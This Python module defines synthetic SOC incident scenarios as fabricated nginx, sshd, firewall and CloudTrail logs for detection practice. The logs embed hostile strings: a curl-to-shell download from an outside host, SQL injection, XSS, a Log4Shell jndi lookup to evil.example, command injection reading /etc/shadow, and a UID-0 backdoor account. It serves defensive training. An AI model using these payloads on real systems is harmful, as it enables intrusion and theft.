"""Built-in realistic SOC incident scenarios for immediate interactive analysis."""

SCENARIOS: dict[str, dict[str, str]] = {
    "mixed_incident": {
        "name": "Mixed Enterprise SOC Incident (Multi-Stage Kill Chain)",
        "format": "auto",
        "description": "Combines SSH brute-force + compromise + sudo escalation, SQLi/path-traversal web attack with high-entropy payload spike, and C2 beaconing + data exfiltration.",
        "logs": """# === 1. Normal Baseline Traffic ===
2026-12-02T09:00:05Z web-prod-01 nginx: 10.10.1.25 - alice [02/Dec/2026:09:00:05 +0000] "GET / HTTP/1.1" 200 4120 "-" "Mozilla/5.0"
10.10.1.25 - alice [02/Dec/2026:09:00:12 +0000] "GET /api/v1/health HTTP/1.1" 200 128 "-" "Mozilla/5.0"
10.10.1.26 - bob [02/Dec/2026:09:01:02 +0000] "GET /dashboard HTTP/1.1" 200 8420 "-" "Mozilla/5.0"
10.10.1.25 - alice [02/Dec/2026:09:02:18 +0000] "POST /api/v1/orders HTTP/1.1" 201 512 "-" "Mozilla/5.0"
10.10.1.27 - carol [02/Dec/2026:09:03:44 +0000] "GET /static/app.js HTTP/1.1" 200 19240 "-" "Mozilla/5.0"

# === 2. SSH Brute Force -> Compromise -> Sudo Priv-Esc (185.220.101.42) ===
2026-12-02T03:12:01Z auth-bastion sshd[4412]: Failed password for invalid user admin from 185.220.101.42 port 51234 ssh2
2026-12-02T03:12:08Z auth-bastion sshd[4415]: Failed password for root from 185.220.101.42 port 51240 ssh2
2026-12-02T03:12:15Z auth-bastion sshd[4419]: Failed password for deploy from 185.220.101.42 port 51245 ssh2
2026-12-02T03:12:22Z auth-bastion sshd[4423]: Failed password for postgres from 185.220.101.42 port 51251 ssh2
2026-12-02T03:12:29Z auth-bastion sshd[4428]: Failed password for ubuntu from 185.220.101.42 port 51258 ssh2
2026-12-02T03:12:41Z auth-bastion sshd[4434]: Accepted password for deploy from 185.220.101.42 port 51270 ssh2
2026-12-02T03:13:05Z auth-bastion sudo[4451]: deploy : TTY=pts/0 ; PWD=/home/deploy ; USER=root ; COMMAND=/bin/bash -c "curl http://198.51.100.77/stage2.sh | sh"

# === 3. Web App Attack Burst + High-Entropy Payload (45.155.205.91) ===
45.155.205.91 - - [02/Dec/2026:09:05:01 +0000] "GET /.env HTTP/1.1" 404 162 "-" "nuclei/3.1"
45.155.205.91 - - [02/Dec/2026:09:05:02 +0000] "GET /.git/config HTTP/1.1" 403 162 "-" "nuclei/3.1"
45.155.205.91 - - [02/Dec/2026:09:05:03 +0000] "GET /wp-config.php HTTP/1.1" 404 162 "-" "nuclei/3.1"
45.155.205.91 - - [02/Dec/2026:09:05:04 +0000] "GET /actuator/env HTTP/1.1" 404 162 "-" "nuclei/3.1"
45.155.205.91 - - [02/Dec/2026:09:05:05 +0000] "GET /../../etc/passwd HTTP/1.1" 403 162 "-" "nuclei/3.1"
45.155.205.91 - - [02/Dec/2026:09:05:06 +0000] "GET /api/users?id=1%20UNION%20SELECT%20username,password%20FROM%20users-- HTTP/1.1" 500 512 "-" "sqlmap/1.8"
45.155.205.91 - - [02/Dec/2026:09:05:07 +0000] "GET /search?q=%3Cscript%3Ealert(1)%3C/script%3E HTTP/1.1" 403 220 "-" "sqlmap/1.8"
45.155.205.91 - - [02/Dec/2026:09:05:08 +0000] "POST /upload?cmd=whoami;cat%20/etc/shadow HTTP/1.1" 403 220 "-" "sqlmap/1.8"
45.155.205.91 - - [02/Dec/2026:09:05:09 +0000] "POST /api/exec?blob=Z2V0X3NoZWxsX2N2ZTIwMjZfODkxMjM0NTY3ODkwYWJjZGVmZ2hpamtsbW5vcHFyc3R1dnd4eXo9PQ== HTTP/1.1" 500 310 "-" "python-requests/2.31"
45.155.205.91 - - [02/Dec/2026:09:05:10 +0000] "GET /admin/backup.zip HTTP/1.1" 404 162 "-" "gobuster/3.6"
45.155.205.91 - - [02/Dec/2026:09:05:11 +0000] "GET /server-status HTTP/1.1" 403 162 "-" "gobuster/3.6"

# === 4. Internal Lateral Port Scan + C2 Beaconing + Exfiltration (10.10.4.88) ===
2026-12-02T09:06:00Z ALLOW TCP 10.10.4.88 -> 198.51.100.77:443 BYTES=420
2026-12-02T09:06:30Z ALLOW TCP 10.10.4.88 -> 198.51.100.77:443 BYTES=418
2026-12-02T09:07:00Z ALLOW TCP 10.10.4.88 -> 198.51.100.77:443 BYTES=422
2026-12-02T09:07:30Z ALLOW TCP 10.10.4.88 -> 198.51.100.77:443 BYTES=419
2026-12-02T09:08:00Z ALLOW TCP 10.10.4.88 -> 198.51.100.77:443 BYTES=421
2026-12-02T09:08:30Z ALLOW TCP 10.10.4.88 -> 198.51.100.77:443 BYTES=420
2026-12-02T09:09:05Z DROP TCP 10.10.4.88 -> 10.10.2.10:22 BYTES=64
2026-12-02T09:09:06Z DROP TCP 10.10.4.88 -> 10.10.2.10:80 BYTES=64
2026-12-02T09:09:07Z DROP TCP 10.10.4.88 -> 10.10.2.10:445 BYTES=64
2026-12-02T09:09:08Z DROP TCP 10.10.4.88 -> 10.10.2.10:3389 BYTES=64
2026-12-02T09:09:09Z DROP TCP 10.10.4.88 -> 10.10.2.10:5432 BYTES=64
2026-12-02T09:09:10Z DROP TCP 10.10.4.88 -> 10.10.2.10:6379 BYTES=64
2026-12-02T09:10:00Z ALLOW TCP 10.10.4.88 -> 198.51.100.77:8443 BYTES=14850000

# === 5. Cloud Audit Control Tampering ===
{"eventTime":"2026-12-02T09:11:12Z","eventName":"CreateAccessKey","sourceIPAddress":"185.220.101.42","userIdentity":{"userName":"deploy"},"message":"Created IAM access key for backup-admin"}
{"eventTime":"2026-12-02T09:11:45Z","eventName":"StopLogging","sourceIPAddress":"185.220.101.42","userIdentity":{"userName":"deploy"},"message":"Stopped CloudTrail audit trail prod-trail"}""",
    },
    "ssh_bruteforce": {
        "name": "SSH Brute-Force, Password Spray & Sudo Abuse",
        "format": "auth",
        "description": "Focuses on Linux auth.log / sshd attacks: off-hours brute force leading to account compromise and unauthorized sudo.",
        "logs": """2026-12-02T02:01:10Z prod-ssh-01 sshd[1011]: Accepted publickey for ops from 10.0.1.5 port 54001 ssh2
2026-12-02T02:14:01Z prod-ssh-01 sshd[1101]: Failed password for invalid user oracle from 91.240.118.172 port 40112 ssh2
2026-12-02T02:14:04Z prod-ssh-01 sshd[1104]: Failed password for invalid user jenkins from 91.240.118.172 port 40115 ssh2
2026-12-02T02:14:07Z prod-ssh-01 sshd[1108]: Failed password for invalid user git from 91.240.118.172 port 40118 ssh2
2026-12-02T02:14:10Z prod-ssh-01 sshd[1112]: Failed password for root from 91.240.118.172 port 40122 ssh2
2026-12-02T02:14:14Z prod-ssh-01 sshd[1115]: Failed password for support from 91.240.118.172 port 40129 ssh2
2026-12-02T02:14:19Z prod-ssh-01 sshd[1119]: Accepted password for support from 91.240.118.172 port 40133 ssh2
2026-12-02T02:14:45Z prod-ssh-01 sudo[1130]: support : user NOT in sudoers ; TTY=pts/1 ; PWD=/home/support ; USER=root ; COMMAND=/bin/sh
2026-12-02T02:15:02Z prod-ssh-01 useradd[1140]: new user: name=backdoor, UID=0, GID=0, home=/root""",
    },
    "web_intrusion": {
        "name": "Web App Intrusion (SQLi, Log4Shell, Scanner & Entropy Spike)",
        "format": "web",
        "description": "Nginx access log with normal traffic baseline followed by automated scanning, SQLi, XSS, Log4Shell, and high-entropy exfil URLs.",
        "logs": """10.0.5.10 - - [02/Dec/2026:14:00:01 +0000] "GET / HTTP/1.1" 200 3210 "-" "Mozilla/5.0"
10.0.5.11 - - [02/Dec/2026:14:00:15 +0000] "GET /products HTTP/1.1" 200 5412 "-" "Mozilla/5.0"
10.0.5.12 - - [02/Dec/2026:14:01:05 +0000] "GET /pricing HTTP/1.1" 200 2890 "-" "Mozilla/5.0"
10.0.5.10 - - [02/Dec/2026:14:02:10 +0000] "GET /docs HTTP/1.1" 200 4100 "-" "Mozilla/5.0"
10.0.5.13 - - [02/Dec/2026:14:03:20 +0000] "GET /about HTTP/1.1" 200 1980 "-" "Mozilla/5.0"
203.0.113.66 - - [02/Dec/2026:14:04:01 +0000] "GET /robots.txt HTTP/1.1" 404 150 "-" "ffuf/v2.1"
203.0.113.66 - - [02/Dec/2026:14:04:02 +0000] "GET /.env HTTP/1.1" 403 150 "-" "ffuf/v2.1"
203.0.113.66 - - [02/Dec/2026:14:04:03 +0000] "GET /backup.sql HTTP/1.1" 404 150 "-" "ffuf/v2.1"
203.0.113.66 - - [02/Dec/2026:14:04:04 +0000] "GET /admin/login HTTP/1.1" 404 150 "-" "ffuf/v2.1"
203.0.113.66 - - [02/Dec/2026:14:04:05 +0000] "GET /api/search?q=1%27%20OR%201%3D1-- HTTP/1.1" 500 430 "-" "sqlmap/1.7"
203.0.113.66 - - [02/Dec/2026:14:04:06 +0000] "GET /api/item?x=${jndi:ldap://evil.example/a} HTTP/1.1" 400 210 "-" "curl/8.4"
203.0.113.66 - - [02/Dec/2026:14:04:07 +0000] "GET /../../../../etc/passwd HTTP/1.1" 403 180 "-" "ffuf/v2.1"
203.0.113.66 - - [02/Dec/2026:14:04:08 +0000] "POST /collect?d=aHR0cHM6Ly9leGZpbC5leGFtcGxlLmNvbS9kdW1wP2tleT0xMjM0NTY3ODkwYWJjZGVm HTTP/1.1" 200 64 "-" "python-urllib/3.12"
203.0.113.66 - - [02/Dec/2026:14:04:09 +0000] "GET /phpmyadmin/ HTTP/1.1" 404 150 "-" "ffuf/v2.1"
203.0.113.66 - - [02/Dec/2026:14:04:10 +0000] "GET /config.yml HTTP/1.1" 404 150 "-" "ffuf/v2.1\"""",
    },
    "c2_exfil": {
        "name": "C2 Beaconing, Port Scan & Data Exfiltration",
        "format": "firewall",
        "description": "Firewall flow logs revealing periodic 45-second C2 callbacks, internal port sweep, and 18MB outbound exfiltration.",
        "logs": """2026-12-02T11:00:00Z ALLOW TCP 172.16.8.14 -> 198.51.100.99:443 BYTES=512
2026-12-02T11:00:45Z ALLOW TCP 172.16.8.14 -> 198.51.100.99:443 BYTES=516
2026-12-02T11:01:30Z ALLOW TCP 172.16.8.14 -> 198.51.100.99:443 BYTES=510
2026-12-02T11:02:15Z ALLOW TCP 172.16.8.14 -> 198.51.100.99:443 BYTES=514
2026-12-02T11:03:00Z ALLOW TCP 172.16.8.14 -> 198.51.100.99:443 BYTES=512
2026-12-02T11:03:45Z ALLOW TCP 172.16.8.14 -> 198.51.100.99:443 BYTES=515
2026-12-02T11:04:10Z DROP TCP 172.16.8.14 -> 172.16.1.20:21 BYTES=60
2026-12-02T11:04:11Z DROP TCP 172.16.8.14 -> 172.16.1.20:22 BYTES=60
2026-12-02T11:04:12Z DROP TCP 172.16.8.14 -> 172.16.1.20:23 BYTES=60
2026-12-02T11:04:13Z DROP TCP 172.16.8.14 -> 172.16.1.20:80 BYTES=60
2026-12-02T11:04:14Z DROP TCP 172.16.8.14 -> 172.16.1.20:445 BYTES=60
2026-12-02T11:04:15Z DROP TCP 172.16.8.14 -> 172.16.1.20:1433 BYTES=60
2026-12-02T11:04:16Z DROP TCP 172.16.8.14 -> 172.16.1.20:3389 BYTES=60
2026-12-02T11:05:00Z ALLOW TCP 172.16.8.14 -> 198.51.100.99:8443 BYTES=18900000""",
    },
}
